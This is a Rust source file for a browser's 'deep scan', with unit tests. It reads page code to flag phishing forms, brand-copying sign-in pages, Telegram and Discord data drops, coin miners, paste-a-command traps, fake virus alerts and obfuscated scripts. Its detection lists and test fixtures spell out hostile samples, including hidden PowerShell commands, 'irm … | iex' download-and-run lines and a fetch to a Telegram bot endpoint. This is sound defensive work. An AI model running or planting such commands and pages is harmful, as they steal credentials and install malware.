//! "Deep scan": reads the code of a page for the tricks that an address alone cannot show. The code
//! is downloaded (or taken from the page you are on) and read here as text; none of it is run, and
//! nothing about it is sent to anyone.
//!
//! These are rules, each of which can say why it spoke. They can miss a new trick, and finding
//! nothing does not prove a site is honest.

use std::io::Read as _;
use std::time::{Duration, Instant};

use aeronix_core::{web, webcheck};
use serde_json::{json, Value};
use url::Url;

use crate::{App, Ev, Mode};

const PAGE_BYTES: u64 = 2 << 20;
const SCRIPT_BYTES: u64 = 700 << 10;
const MOST_SCRIPTS: usize = 14;
/// The whole scan gives up fetching after this long and reads what it has.
const LONGEST: Duration = Duration::from_secs(25);

#[derive(Debug, PartialEq)]
pub struct Found {
    /// 0 fine, 1 careful, 2 bad, 3 just so you know (the safety card's own numbers).
    pub level: u8,
    pub title: &'static str,
    pub text: String,
}

fn found(level: u8, title: &'static str, text: impl Into<String>) -> Found {
    Found { level, title, text: text.into() }
}

// ---------------------------------------------------------------- reading the page

/// Where the next tag called `name` starts, at or after `from` (all lower case).
fn next_tag(low: &str, name: &str, from: usize) -> Option<usize> {
    let open = format!("<{name}");
    let mut at = from;
    while let Some(i) = low.get(at..).and_then(|rest| rest.find(&open)) {
        let start = at + i;
        match low.as_bytes().get(start + open.len()) {
            Some(b' ' | b'\t' | b'\r' | b'\n' | b'>' | b'/') => return Some(start),
            _ => at = start + 1,
        }
    }
    None
}

/// The end of the tag that starts at `start`: the first ">" that is not inside quotes.
fn tag_end(text: &str, start: usize) -> usize {
    let mut quote = 0u8;
    for (i, c) in text.as_bytes().iter().enumerate().skip(start) {
        match (*c, quote) {
            (b'"' | b'\'', 0) => quote = *c,
            (c, q) if c == q => quote = 0,
            (b'>', 0) => return i,
            _ => {}
        }
    }
    text.len()
}

/// The value of an attribute inside one tag, lower-case names.
fn attribute(tag: &str, name: &str) -> Option<String> {
    let low = tag.to_ascii_lowercase();
    let mut from = 0;
    while let Some(i) = low.get(from..).and_then(|rest| rest.find(name)) {
        let start = from + i;
        from = start + name.len();
        if !low[..start].ends_with([' ', '\t', '\r', '\n', '"', '\'', '/']) {
            continue;
        }
        let rest = tag[from..].trim_start();
        let Some(value) = rest.strip_prefix('=') else { continue };
        let value = value.trim_start();
        return Some(match value.chars().next() {
            Some(q @ ('"' | '\'')) => value[1..].split(q).next().unwrap_or("").to_string(),
            _ => value.split([' ', '\t', '\r', '\n', '>']).next().unwrap_or("").to_string(),
        });
    }
    None
}

/// Every tag called `name`, as written.
fn tags<'a>(page: &'a str, low: &str, name: &str) -> Vec<&'a str> {
    let mut out = Vec::new();
    let mut from = 0;
    while let Some(start) = next_tag(low, name, from) {
        let end = tag_end(page, start);
        out.push(&page[start..end]);
        from = end.max(start + 1);
        if out.len() >= 400 {
            break;
        }
    }
    out
}

/// What is between each `<name ...>` and its `</name>`: (the opening tag, the inside).
fn blocks<'a>(page: &'a str, low: &str, name: &str) -> Vec<(&'a str, &'a str)> {
    let close = format!("</{name}");
    let mut out = Vec::new();
    let mut from = 0;
    while let Some(start) = next_tag(low, name, from) {
        let inside = (tag_end(page, start) + 1).min(page.len());
        let end = low[inside..].find(&close).map_or(page.len(), |i| inside + i);
        out.push((&page[start..inside.saturating_sub(1).max(start)], &page[inside..end]));
        from = end.max(start + 1);
        if out.len() >= 400 {
            break;
        }
    }
    out
}

/// The words a person would see: no scripts, styles, comments or tags (lower case).
fn visible(low: &str) -> String {
    let mut out = String::with_capacity(low.len() / 4);
    let mut rest = low;
    while let Some(i) = rest.find('<') {
        out.push_str(&rest[..i]);
        out.push(' ');
        rest = &rest[i..];
        let skip = [("<!--", "-->"), ("<script", "</script"), ("<style", "</style"), ("<template", "</template")].iter().find(|(open, _)| rest.starts_with(open));
        rest = match skip {
            Some((_, close)) => rest.find(close).map_or("", |j| &rest[j + close.len()..]),
            None => rest,
        };
        rest = rest.find('>').map_or("", |j| &rest[j + 1..]);
    }
    out.push_str(rest);
    out.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// The scripts a page loads from somewhere else.
pub fn script_addresses(page: &Url, html: &str) -> Vec<Url> {
    let low = html.to_ascii_lowercase();
    let base = tags(html, &low, "base").first().and_then(|t| attribute(t, "href")).and_then(|h| page.join(&h).ok()).unwrap_or_else(|| page.clone());
    let mut out: Vec<Url> = Vec::new();
    for tag in tags(html, &low, "script") {
        if let Some(u) = attribute(tag, "src").and_then(|src| base.join(&src.replace("&amp;", "&")).ok()) {
            if matches!(u.scheme(), "http" | "https") && !out.contains(&u) {
                out.push(u);
            }
        }
    }
    out
}

// ---------------------------------------------------------------- the rules

/// Places that sign people in for other sites, where a password form may honestly send you.
const SIGN_IN: &[&str] = &["accounts.google.com", "login.microsoftonline.com", "login.live.com", "appleid.apple.com", "facebook.com", "auth0.com", "okta.com", "github.com"];
const MINERS: &[&str] = &["coinhive.min.js", "coinhive.com/lib", "coin-hive.com", "cryptonight.wasm", "webminepool", "minero.cc", "crypto-loot", "cryptoloot", "coinimp", "deepminer", "jsecoin.com"];
const CHAT_DROPS: &[(&str, &str)] = &[("api.telegram.org/bot", "Telegram"), ("discord.com/api/webhooks/", "Discord"), ("discordapp.com/api/webhooks/", "Discord")];
const ALARMS: &[&str] = &["your computer is infected", "your pc is infected", "virus detected", "windows defender alert", "do not close this window", "do not shut down", "call microsoft", "call apple support", "your computer has been locked", "your computer has been blocked", "toll free", "your files will be deleted"];
const SIGN_IN_WORDS: &[&str] = &["log in", "login", "log-in", "sign in", "signin", "sign-in", "verify", "verification", "password", "account", "secure"];

fn has_word(text: &str, word: &str) -> bool {
    text.split(|c: char| !c.is_ascii_alphanumeric()).any(|w| w == word)
}

/// An address that really is one of the names scams copy.
fn well_known(host: &str) -> bool {
    let site = web::registrable(host);
    webcheck::BRANDS.iter().any(|(brand, own)| (site.split('.').next() == Some(brand) && webcheck::patterns(host).is_none()) || own.iter().any(|o| web::is_within(host, o)))
}

/// Names that are also ordinary words, so a title has to use them as a sign-in does.
const ALSO_WORDS: &[&str] = &["apple", "amazon", "chase", "steam", "outlook", "discord"];

/// The brand a page's title claims to be a sign-in for, when its address is not that brand's.
fn pretends_to_be(title: &str, host: &str) -> Option<&'static str> {
    // A site that is one of these brands may name the others ("Sign in with Google").
    if !SIGN_IN_WORDS.iter().any(|w| title.contains(w)) || title.contains("how to") || well_known(host) {
        return None;
    }
    let plain = title.split(|c: char| !c.is_ascii_alphanumeric()).filter(|w| !w.is_empty()).collect::<Vec<_>>().join(" ");
    webcheck::BRANDS.iter().map(|(brand, _)| *brand).find(|b| {
        has_word(title, b)
            && !plain.contains(&format!("with {b}"))
            && (!ALSO_WORDS.contains(b)
                || [format!("{b} sign in"), format!("{b} login"), format!("{b} log in"), format!("{b} id"), format!("{b} account"), format!("in to {b}"), format!("in to your {b}"), format!("login to {b}")].iter().any(|p| plain.contains(p.as_str())))
    })
}

fn scrambled(code: &str) -> bool {
    let tight: String = code.chars().filter(|c| !c.is_whitespace()).collect();
    ["eval(function(p,a,c,k,e", "eval(atob(", "eval(unescape(", "document.write(unescape(", "document.write(atob(", "eval(string.fromcharcode("].iter().any(|s| tight.contains(s))
        || tight.split("string.fromcharcode(").skip(1).any(|after| after.split(')').next().is_some_and(|args| args.len() > 300 && args.bytes().all(|b| b.is_ascii_digit() || b == b',')))
}

/// Reads one page. `scripts` are the files it loads, as (address, code).
pub fn analyze(page: &Url, html: &str, scripts: &[(String, String)]) -> Vec<Found> {
    let low = html.to_ascii_lowercase();
    let host = page.host_str().unwrap_or("").to_ascii_lowercase();
    let site = web::registrable(&host);
    let words = visible(&low);
    // Scam pages say little; a long page that quotes a scam's words is usually writing about it.
    let short = words.len() < 4000;
    // All the code: what is written in the page, and the files it loads.
    let mut code = String::new();
    for (tag, inside) in blocks(&low, &low, "script") {
        // Data written in a script tag (an article's text, say) is not code.
        if attribute(tag, "type").is_some_and(|t| t.contains("json")) {
            continue;
        }
        code.push_str(inside);
        code.push('\n');
    }
    for tag in tags(html, &low, "script") {
        code.push_str(&attribute(tag, "src").unwrap_or_default().to_ascii_lowercase());
        code.push('\n');
    }
    for (_, text) in scripts {
        code.push_str(&text.to_ascii_lowercase());
        code.push('\n');
    }

    let inputs = tags(html, &low, "input");
    let kind = |tag: &str| attribute(tag, "type").unwrap_or_default().to_ascii_lowercase();
    let asks_password = inputs.iter().any(|t| kind(t) == "password");
    let card_field = |t: &&str| {
        let named = format!("{} {}", attribute(t, "autocomplete").unwrap_or_default(), attribute(t, "name").unwrap_or_default()).to_ascii_lowercase();
        ["cc-number", "cardnumber", "card_number", "card-number", "ccnum"].iter().any(|n| named.contains(n))
    };
    let asks_card = inputs.iter().any(card_field);
    let sensitive = asks_password || asks_card;
    let what = if asks_card { "card number" } else { "password" };

    let mut out = Vec::new();

    if sensitive && page.scheme() == "http" && !webcheck::is_local_host(&host) {
        out.push(found(2, "Sign-in without encryption", format!("It asks for a {what} on an unencrypted page, so others on the network can read it.")));
    }
    for (tag, inside) in blocks(html, &low, "form") {
        let inside_low = inside.to_ascii_lowercase();
        let fields = tags(inside, &inside_low, "input");
        if !fields.iter().any(|t| kind(t) == "password" || card_field(t)) {
            continue;
        }
        let Some(to) = attribute(tag, "action").and_then(|a| page.join(&a.replace("&amp;", "&")).ok()) else { continue };
        let Some(other) = to.host_str().map(str::to_ascii_lowercase) else { continue };
        if web::registrable(&other) != site && !SIGN_IN.iter().any(|s| web::is_within(&other, s)) {
            // Some honest companies sign you in on a second address of theirs, so this alone is a
            // "careful"; it is worse when the second address is itself a bad one.
            let bad = to.scheme() == "http" || other.parse::<std::net::IpAddr>().is_ok() || web::classify(&other).is_some();
            out.push(found(if bad { 2 } else { 1 }, "Your details go elsewhere", format!("What you type in its sign-in or payment form is sent to {other}, not to {site}.")));
            break;
        }
    }
    let title = blocks(html, &low, "title").first().map(|(_, t)| t.to_ascii_lowercase()).unwrap_or_default();
    let named = tags(html, &low, "meta").iter().filter(|t| attribute(t, "property").is_some_and(|p| p.eq_ignore_ascii_case("og:site_name"))).filter_map(|t| attribute(t, "content")).collect::<Vec<_>>().join(" ").to_ascii_lowercase();
    if sensitive && short {
        if let Some(brand) = pretends_to_be(&format!("{title} {named}"), &host) {
            out.push(found(2, "Copy of a sign-in page", format!("The page calls itself \"{brand}\" and asks for a {what}, but {site} does not belong to {brand}.")));
        }
    }
    if let Some((_, chat)) = CHAT_DROPS.iter().find(|(drop, _)| code.contains(drop)) {
        if !web::is_within(&host, "discord.com") && !web::is_within(&host, "telegram.org") {
            out.push(found(if sensitive { 2 } else { 1 }, "Sends to a private chat", format!("Its code can send what you type straight to a {chat} chat. Scam pages collect stolen details this way.")));
        }
    }
    if MINERS.iter().any(|m| code.contains(m)) {
        out.push(found(2, "Hidden coin miner", "Its code uses your processor to make money for someone else."));
    }
    let copies = code.contains("clipboard.writetext") || code.contains("execcommand('copy')") || code.contains("execcommand(\"copy\")");
    let told_to_paste = short && ["windows + r", "windows+r", "win + r", "win+r", "windows key + r", "windows button + r"].iter().any(|k| words.contains(k)) && ["ctrl + v", "ctrl+v"].iter().any(|k| words.contains(k));
    let hidden_command = ["-windowstyle hidden", "-w hidden", "-encodedcommand", "powershell -enc", "mshta http", "mshta.exe http"].iter().any(|k| code.contains(k) || (short && words.contains(k)));
    if told_to_paste || (copies && hidden_command) {
        out.push(found(2, "Paste-this-command trap", "It tries to get you to paste a command into Windows. Doing that installs malware. No real check or CAPTCHA asks for it."));
    } else if copies && ["| iex", "|iex", "downloadstring", "invoke-expression"].iter().any(|k| code.contains(k) || words.contains(k)) {
        out.push(found(1, "Copies a command", "It can put a command that downloads and runs a program on your clipboard. Paste it only if you trust this site."));
    }
    let alarms = ALARMS.iter().filter(|a| words.contains(*a)).count();
    let traps_you = ["requestfullscreen", "onbeforeunload", "keyboard.lock("].iter().any(|k| code.contains(k)) || tags(&low, &low, "audio").iter().any(|t| t.contains("autoplay"));
    if short && alarms >= 2 && traps_you {
        out.push(found(2, "Fake virus warning", "It tries to frighten you and hold the screen so you call a number or install something. Close it and do not call."));
    }
    let program_at_once = tags(html, &low, "meta").iter().any(|t| {
        attribute(t, "http-equiv").is_some_and(|h| h.eq_ignore_ascii_case("refresh"))
            && attribute(t, "content").is_some_and(|c| {
                let target = c.to_ascii_lowercase();
                let path = target.split("url=").nth(1).unwrap_or("").split(['?', '#']).next().unwrap_or("").trim_matches(['\'', '"', ' ']).to_string();
                [".exe", ".msi", ".scr", ".bat", ".cmd", ".ps1", ".apk"].iter().any(|e| path.ends_with(e))
            })
    });
    if program_at_once {
        out.push(found(2, "Downloads by itself", "It starts downloading a program without being asked."));
    }
    // Big sites scramble code to slow down people who attack their sign-in.
    if scrambled(&code) && !well_known(&host) {
        out.push(found(1, "Scrambled code", "Part of its code is disguised to hide what it does. Honest sites rarely need that."));
    }

    if out.is_empty() {
        out.push(found(0, "Page code", "No sign-in traps, coin miners, fake virus warnings or paste-a-command tricks found."));
    }
    if sensitive && out.iter().all(|f| f.level < 2) {
        out.push(found(3, "It asks for details", format!("This page asks for a {what}. Check that the address is really the site you meant.")));
    }
    out
}

// ---------------------------------------------------------------- downloading

/// Only the open internet is fetched: never this PC or your home network.
fn public(u: &Url) -> bool {
    matches!(u.scheme(), "http" | "https") && u.host_str().is_some_and(|h| !webcheck::is_local_host(&h.to_ascii_lowercase()))
}

/// Fetches text without cookies, checking every step of a redirect. (where it ended up, the text)
fn download(from: &Url, limit: u64) -> Result<(Url, String), String> {
    // Asks the way the browser itself does: some scam pages show scanners something harmless.
    let agent = ureq::AgentBuilder::new().redirects(0).timeout(Duration::from_secs(10)).user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36 Edg/140.0.0.0").build();
    let mut at = from.clone();
    for _ in 0..8 {
        if !public(&at) {
            return Err("It leads to an address on your own PC or network, which is not fetched.".into());
        }
        let reply = match agent.get(at.as_str()).set("Accept", "text/html,*/*").call() {
            Ok(r) => r,
            Err(ureq::Error::Status(code, _)) => return Err(format!("The site did not let the scanner in (error {code}). On an open page, right-click and choose \"Deep scan this page\" instead.")),
            Err(_) => return Err("The site could not be reached.".into()),
        };
        if (300..400).contains(&reply.status()) {
            at = reply.header("Location").and_then(|to| at.join(to).ok()).ok_or("The site sent a broken redirect.")?;
            continue;
        }
        let mut body = Vec::new();
        reply.into_reader().take(limit).read_to_end(&mut body).map_err(|_| "The download broke off.")?;
        return Ok((at, String::from_utf8_lossy(&body).into_owned()));
    }
    Err("It redirects too many times.".into())
}

/// The whole scan. `html` is the page as it is on screen, when the scan is of the page you are on.
pub fn scan(address: &str, html: Option<String>) -> Vec<Found> {
    let started = Instant::now();
    let Ok(start) = Url::parse(address) else { return vec![found(3, "Page code", "This address has no code to read.")] };
    let (page, html) = match html {
        Some(html) => (start.clone(), html),
        None => match download(&start, PAGE_BYTES) {
            Ok(got) => got,
            Err(why) => return vec![found(3, "Page code", format!("The code could not be read. {why}"))],
        },
    };
    // Ad and tracker files are left alone, as Shields leaves them: fetching one would tell that
    // company about you. Their addresses are still read as part of the page.
    let ad = |u: &Url| u.host_str().is_some_and(|h| webcheck::AD_NETWORKS.iter().any(|n| web::is_within(h, n)));
    let wanted: Vec<Url> = script_addresses(&page, &html).into_iter().filter(|u| !ad(u)).collect();
    let mut scripts = Vec::new();
    for u in wanted.iter().take(MOST_SCRIPTS) {
        if started.elapsed() > LONGEST {
            break;
        }
        if let Ok((_, text)) = download(u, SCRIPT_BYTES) {
            scripts.push((u.to_string(), text));
        }
    }
    let mut out = analyze(&page, &html, &scripts);
    let host = page.host_str().unwrap_or("").to_string();
    if web::registrable(&host) != web::registrable(start.host_str().unwrap_or("")) {
        out.insert(0, found(1, "Ends up elsewhere", format!("The link leads on to {host}.")));
        if let Some(threat) = web::classify(&host.to_ascii_lowercase()) {
            out.insert(0, found(threat.level, "Where it ends up", threat.reason));
        }
    }
    let bytes = html.len() + scripts.iter().map(|s| s.1.len()).sum::<usize>();
    let missed = if wanted.len() > scripts.len() { format!(" {} more were not read.", wanted.len() - scripts.len()) } else { String::new() };
    let files = if scripts.len() == 1 { "file" } else { "files" };
    out.push(found(3, "What was read", format!("The page and {} script {files}, {} KB.{missed}", scripts.len(), bytes / 1024)));
    out
}

// ---------------------------------------------------------------- the safety card

/// Adds what the code showed to the card, and raises its verdict if that is worse.
fn merge(card: &mut Value, results: &[Found]) {
    let before = card["level"].as_u64().unwrap_or(0) as u8;
    let worst = results.iter().filter(|f| f.level <= 2).map(|f| f.level).max().unwrap_or(0);
    if let Some(checks) = card["checks"].as_array_mut() {
        checks.extend(results.iter().map(|f| json!({"state": f.level, "title": f.title, "text": f.text})));
    }
    if worst > before {
        let why = results.iter().find(|f| f.level == worst).map(|f| f.text.clone()).unwrap_or_default();
        card["level"] = worst.into();
        card["title"] = if worst == 2 { "Dangerous: do not use it" } else { "Be careful" }.into();
        card["summary"] = if worst == 2 { format!("{why} Close it. If you already typed a password there, change it on the real site.") } else { why }.into();
    } else if before == 0 && results.iter().any(|f| f.title == "Page code" && f.level == 0) {
        card["summary"] = "Nothing suspicious in the address or in the page's code. No check is perfect, so still be careful before typing a password.".into();
    }
    card["deep"] = "done".into();
}

impl App {
    /// "Deep scan" on the safety card. `html` is given when the page is the one you are on.
    pub(crate) fn deep_scan(&mut self, html: Option<String>) {
        if self.mode != Mode::Safety || self.safety_card["deep"] != "ready" {
            return;
        }
        self.safety_card["deep"] = "running".into();
        self.show_safety_card();
        let (address, proxy) = (self.safety_url.clone(), self.proxy.clone());
        std::thread::spawn(move || {
            let results = scan(&crate::privacy::real(&address), html);
            let _ = proxy.send_event(Ev::DeepScan(address, results));
        });
    }

    pub(crate) fn deep_scanned(&mut self, address: &str, results: &[Found]) {
        if self.mode != Mode::Safety || self.safety_url != address || self.safety_card["deep"] != "running" {
            return;
        }
        merge(&mut self.safety_card, results);
        self.show_safety_card();
    }

    fn show_safety_card(&self) {
        if let Some(o) = &self.overlay {
            let _ = o.evaluate_script(&format!("showSafety({})", self.safety_card));
        }
    }

    /// "Deep scan this page", from the right-click menu: the card for the page, then its code as it
    /// stands on screen.
    pub(crate) fn deep_scan_page(&mut self, tab: u32) {
        let Some(i) = self.tab_index(tab) else { return };
        let url = self.tabs[i].url.clone();
        self.check_link(tab, &json!({"url": url, "asked": true}));
        let proxy = self.proxy.clone();
        let _ = self.tabs[i].view.evaluate_script_with_callback("document.documentElement.outerHTML.slice(0, 2000000)", move |reply| {
            let html = serde_json::from_str::<String>(&reply).unwrap_or_default();
            let _ = proxy.send_event(Ev::PageCode(tab, url.clone(), html));
        });
    }

    pub(crate) fn page_code(&mut self, tab: u32, url: &str, html: String) {
        if tab == self.active && self.safety_url == url {
            self.deep_scan(Some(html).filter(|h| !h.is_empty()));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn read(url: &str, html: &str) -> Vec<Found> {
        analyze(&Url::parse(url).unwrap(), html, &[])
    }
    fn worst(url: &str, html: &str) -> u8 {
        read(url, html).iter().filter(|f| f.level <= 2).map(|f| f.level).max().unwrap_or(0)
    }
    fn says(url: &str, html: &str, title: &str) -> bool {
        read(url, html).iter().any(|f| f.title == title)
    }

    #[test]
    fn a_fake_sign_in_page_is_caught() {
        let page = r#"<html><head><title>PayPal - Log in to your account</title></head><body><form action="https://collect.example.net/p"><input type="email" name="e"><input type = 'password' name=p></form></body></html>"#;
        let u = "https://secure-check.example.org/login";
        assert!(says(u, page, "Your details go elsewhere"));
        assert!(says(u, page, "Copy of a sign-in page"));
        assert_eq!(worst(u, page), 2);
        assert!(says(u, r#"<title>Steam - Sign In</title><input type="password">"#, "Copy of a sign-in page"));
        assert!(says("http://shop.example.org/", r#"<input type="password">"#, "Sign-in without encryption"));
        assert!(says(u, r#"<input type=password><script>fetch("https://api.telegram.org/bot123:abc/sendMessage")</script>"#, "Sends to a private chat"));
    }

    #[test]
    fn honest_sign_in_pages_are_left_alone() {
        for (url, page) in [
            ("https://www.paypal.com/signin", r#"<title>Log in to your PayPal account</title><form action="/signin"><input type="password"></form>"#),
            ("https://shop.example.com/", r#"<title>Sign in with Google or your password</title><form action="https://shop.example.com/in"><input type="password"></form><a>Sign in with Google</a>"#),
            ("https://app.example.com/", r#"<title>Example account</title><form action="https://login.microsoftonline.com/x"><input type="password"></form>"#),
            ("https://news.example.com/", r#"<title>How the Win+R shortcut works</title><p>Press Win+R to open Run.</p><script src="/a.js"></script>"#),
            ("https://news.example.com/scam", r#"<p>The popup said your computer is infected and do not close this window.</p>"#),
            ("https://example.com/", r#"<h1>Hello</h1><script>var a = String.fromCharCode(65); eval("1")</script>"#),
            ("https://cooking.example/", r#"<title>Apple pie recipes - log in</title><input type="password">"#),
            ("https://money.example/", r#"<title>How to secure your PayPal account</title><input type="password">"#),
            ("https://news.example.com/a", r#"<script type="application/ld+json">{"body":"api.telegram.org/bot coinhive.min.js"}</script>"#),
            ("https://login.live.com/", r#"<script>eval(atob("x"))</script>"#),
        ] {
            assert_eq!(worst(url, page), 0, "{url}: {:?}", read(url, page));
        }
    }

    #[test]
    fn traps_in_the_code_are_caught() {
        let paste = r#"<p>To verify you are human press Windows + R, then Ctrl + V and Enter.</p>"#;
        assert!(says("https://x.example/", paste, "Paste-this-command trap"));
        let sneaky = r#"<script>navigator.clipboard.writeText("powershell -w hidden -c iwr x")</script>"#;
        assert!(says("https://x.example/", sneaky, "Paste-this-command trap"));
        let install = r#"<pre>irm get.example.sh | iex</pre><script>navigator.clipboard.writeText(c)</script>"#;
        assert_eq!(worst("https://tool.example/", install), 1);
        let scare = r#"<h1>Windows Defender Alert</h1><p>Your computer is infected. Do not close this window.</p><script>document.body.requestFullscreen()</script>"#;
        assert!(says("https://x.example/", scare, "Fake virus warning"));
        assert!(says("https://x.example/", r#"<script src="https://coinhive.com/lib/coinhive.min.js"></script>"#, "Hidden coin miner"));
        assert!(says("https://x.example/", r#"<meta http-equiv="refresh" content="0; url=/setup.exe">"#, "Downloads by itself"));
        assert!(says("https://x.example/", r#"<script>eval(atob("YWxlcnQoMSk="))</script>"#, "Scrambled code"));
        let from_file = analyze(&Url::parse("https://x.example/").unwrap(), "<p>hi</p>", &[("https://x.example/a.js".into(), "eval(function(p,a,c,k,e,d){})".into())]);
        assert!(from_file.iter().any(|f| f.title == "Scrambled code"));
    }

    #[test]
    fn scripts_are_found_and_the_home_network_is_left_alone() {
        let page = Url::parse("https://a.example/dir/page").unwrap();
        let found = script_addresses(&page, r#"<script src="app.js?v=1&amp;x=2"></script><SCRIPT SRC='//cdn.example/x.js'></SCRIPT><script>inline()</script><script src="data:text/javascript,1"></script>"#);
        assert_eq!(found.iter().map(Url::as_str).collect::<Vec<_>>(), ["https://a.example/dir/app.js?v=1&x=2", "https://cdn.example/x.js"]);
        for local in ["http://192.168.1.1/", "http://localhost/", "file:///c:/x"] {
            assert!(!public(&Url::parse(local).unwrap()), "{local}");
        }
        assert!(read("https://x.example/", "<p>caf\u{e9} <input type=\"te\u{f1}\"> \u{1f600}</p>").iter().all(|f| f.level != 2));
    }

    /// Visits real sites: `cargo test -p aeronix-browser well_known_sites -- --ignored --nocapture`.
    #[test]
    #[ignore = "uses the network"]
    fn well_known_sites_raise_no_alarm() {
        let sites = [
            "https://www.youtube.com/", "https://www.google.com/", "https://accounts.google.com/", "https://www.facebook.com/", "https://www.instagram.com/accounts/login/",
            "https://github.com/login", "https://www.paypal.com/signin", "https://login.live.com/", "https://www.amazon.com/", "https://www.netflix.com/login",
            "https://discord.com/login", "https://store.steampowered.com/login/", "https://www.roblox.com/login", "https://www.reddit.com/login/", "https://x.com/",
            "https://www.wikipedia.org/", "https://www.tiktok.com/login", "https://www.linkedin.com/login", "https://shopee.ph/", "https://www.lazada.com.ph/",
            "https://www.gcash.com/", "https://online.bdo.com.ph/", "https://www.twitch.tv/", "https://www.bleepingcomputer.com/", "https://stackoverflow.com/users/login",
            "https://wordpress.com/log-in", "https://www.epicgames.com/", "https://chocolatey.org/install", "https://bun.sh/", "https://scoop.sh/",
        ];
        let mut alarms = 0;
        for site in sites {
            let results = scan(site, None);
            let worst = results.iter().filter(|f| f.level <= 2).map(|f| f.level).max().unwrap_or(0);
            alarms += usize::from(worst == 2);
            let spoke: Vec<String> = results.iter().filter(|f| worst > 0 && f.level <= 2).map(|f| format!("[{}] {}: {}", f.level, f.title, f.text)).collect();
            println!("{worst} {site} | {} | {}", results.last().map(|f| f.text.as_str()).unwrap_or(""), spoke.join(" / "));
        }
        assert_eq!(alarms, 0);
    }

    #[test]
    fn the_card_takes_on_what_the_code_showed() {
        let mut card = json!({"level": 0, "title": "No danger found", "summary": "x", "checks": [], "deep": "running"});
        merge(&mut card, &[found(2, "Fake virus warning", "Scary."), found(3, "What was read", "1 KB")]);
        assert_eq!((card["level"].as_u64(), card["deep"].as_str(), card["checks"].as_array().map(Vec::len)), (Some(2), Some("done"), Some(2)));
        assert!(card["summary"].as_str().unwrap().starts_with("Scary."));
    }
}
